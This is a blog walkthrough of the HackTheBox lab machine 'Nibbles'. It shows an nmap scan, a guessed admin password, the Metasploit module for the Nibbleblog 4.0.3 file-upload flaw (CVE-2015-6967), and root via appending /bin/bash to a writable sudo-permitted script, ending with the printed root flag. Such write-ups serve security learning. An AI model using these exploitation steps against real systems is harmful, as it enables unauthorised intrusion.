---
title: "Hackthebox Nibbles Walkthrough"
description: "Hackthebox Nibbles Walkthrough"
date: 2026-12-16 21:02:16 +0530
categories: [Walkthrough]
tags: [hackthebox,Nibbles,Walkthrough,Linux]
image :
    path : /assets/img/nibbles/banner.png
---

- Nibbles is a Linux Easy Level Machine . it runs an old `Nibbleblog` CMS which is vulnerable to an authenticated file upload , and after getting a shell we find a `sudo` entry on a writable `monitor.sh` script that hands us root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/Desktop/HTB/nibbles]
â””â”€$ nmap -sC -sV -p- 10.10.10.75 --min-rate=1500
Nmap scan report for 10.10.10.75
Host is up (0.28s latency).
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![](/assets/img/nibbles/20250616093001.png)

- just ssh and http . let's look at the web page , it only says `Hello world!` . nothing on the page itself , but the trick here is to look at the page source .

![](/assets/img/nibbles/20250616093008.png)

- in the source code there is a comment pointing to a directory `/nibbleblog/` . so the actual application is hidden one level deep .

![](/assets/img/nibbles/20250616094722.png)

![](/assets/img/nibbles/20250616094729.png)

- i browse to `/nibbleblog/` and it's a `Nibbleblog` CMS . a bit of directory brute forcing on it reveals the `admin.php` login page and the `README` which tells me the version is `4.0.3` .

![](/assets/img/nibbles/20250616095204.png)

![](/assets/img/nibbles/20250616100421.png)

![](/assets/img/nibbles/20250616095216.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- now i need credentials for the admin panel . the box is called `Nibbles` so the obvious guess is the username `admin` with the password `nibbles` , and it logs me straight in . sometimes these easy boxes just want you to try the obvious thing .

![](/assets/img/nibbles/20250616100020.png)

![](/assets/img/nibbles/20250616100040.png)

- Nibbleblog `4.0.3` is vulnerable to an authenticated arbitrary file upload (`CVE-2015-6967`) through the `My image` plugin . metasploit has a module for it , so i just use `exploit/multi/http/nibbleblog_file_upload` , feed it my admin creds and the path , and run it .

```
msf > use exploit/multi/http/nibbleblog_file_upload  
msf exploit(nibbleblog_file_upload) > set USERNAME admin
msf exploit(nibbleblog_file_upload) > set PASSWORD nibbles
msf exploit(nibbleblog_file_upload) > exploit
```

![](/assets/img/nibbles/20250616100506.png)

![](/assets/img/nibbles/20250616100613.png)

- and i get a shell back as the user `nibbler` . i grab the user flag and move on to privilege escalation .

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- as always , `sudo -l` first . it tells me nibbler can run `/home/nibbler/personal/stuff/monitor.sh` as root with no password .

![](/assets/img/nibbles/20250616101011.png)

![](/assets/img/nibbles/20250616101056.png)

- the best part is that this script is inside nibbler's own home , so i fully control it . i just append a bash shell to it and run it through sudo

```
echo "/bin/bash" >> monitor.sh
chmod +x monitor.sh
sudo ./monitor.sh
```

![](/assets/img/nibbles/20250616101144.png)

![](/assets/img/nibbles/20250616101559.png)

```
root@Nibbles:~/personal/stuff# whoami
root
root@Nibbles:/root# cat root.txt
93fbd79343e643b189f2a30bd1bafa19
```

- and we are root . Nibbles is a clean little box , hidden app in the source , a guessable cred , a known CMS exploit , and a writable sudo script for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
